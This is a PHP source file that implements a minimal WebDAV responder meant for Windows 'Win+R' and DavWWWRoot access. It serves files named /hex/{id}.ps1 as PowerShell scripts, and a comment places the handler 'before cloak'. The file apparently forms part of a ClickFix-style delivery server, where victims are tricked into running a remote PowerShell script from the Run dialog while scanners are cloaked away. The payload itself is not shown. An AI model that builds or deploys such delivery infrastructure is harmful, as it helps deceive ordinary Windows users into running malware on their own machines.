<?php
/**
 * Минимальный WebDAV для Win+R (Windows WebClient / DavWWWRoot).
 */

function webdav_hex_id_from_request(): string {
    $hex = isset($_GET['hex']) ? sanitize_stream_path((string)$_GET['hex']) : '';
    if ($hex !== '') {
        return $hex;
    }
    $uri = parse_url($_SERVER['REQUEST_URI'] ?? '', PHP_URL_PATH) ?: '';
    if (preg_match('#/hex/([a-zA-Z0-9_-]+)(?:\.ps1)?/?$#', $uri, $m)) {
        return sanitize_stream_path($m[1]);
    }
    return '';
}

function webdav_send_options(): void {
    header('HTTP/1.1 200 OK');
    header('Allow: GET, HEAD, OPTIONS, PROPFIND');
    header('DAV: 1, 2');
    header('MS-Author-Via: DAV');
    header('Content-Length: 0');
}

function webdav_send_propfind(string $hexId): void {
    $href = '/hex/' . rawurlencode($hexId) . '.ps1';
    $name = htmlspecialchars($hexId . '.ps1', ENT_XML1 | ENT_QUOTES, 'UTF-8');
    $hrefEsc = htmlspecialchars($href, ENT_XML1 | ENT_QUOTES, 'UTF-8');
    $body = '<?xml version="1.0" encoding="utf-8"?>'
        . '<D:multistatus xmlns:D="DAV:">'
        . '<D:response>'
        . '<D:href>' . $hrefEsc . '</D:href>'
        . '<D:propstat><D:prop>'
        . '<D:displayname>' . $name . '</D:displayname>'
        . '<D:getcontenttype>text/plain</D:getcontenttype>'
        . '<D:getcontentlength>4096</D:getcontentlength>'
        . '<D:resourcetype/>'
        . '<D:getlastmodified>' . gmdate('D, d M Y H:i:s') . ' GMT</D:getlastmodified>'
        . '</D:prop><D:status>HTTP/1.1 200 OK</D:status></D:propstat>'
        . '</D:response>'
        . '</D:multistatus>';
    header('HTTP/1.1 207 Multi-Status');
    header('Content-Type: application/xml; charset=utf-8');
    header('Content-Length: ' . strlen($body));
    header('DAV: 1, 2');
    header('MS-Author-Via: DAV');
    echo $body;
}

/** OPTIONS/PROPFIND для /hex/{id}.ps1 — до кloak. */
function webdav_maybe_respond_hex(): bool {
    $method = strtoupper($_SERVER['REQUEST_METHOD'] ?? 'GET');
    if (!in_array($method, ['OPTIONS', 'PROPFIND'], true)) {
        return false;
    }
    $hexId = webdav_hex_id_from_request();
    if ($hexId === '') {
        return false;
    }
    if ($method === 'OPTIONS') {
        webdav_send_options();
        return true;
    }
    webdav_send_propfind($hexId);
    return true;
}

function webdav_mark_response(): void {
    header('DAV: 1, 2');
    header('MS-Author-Via: DAV');
}
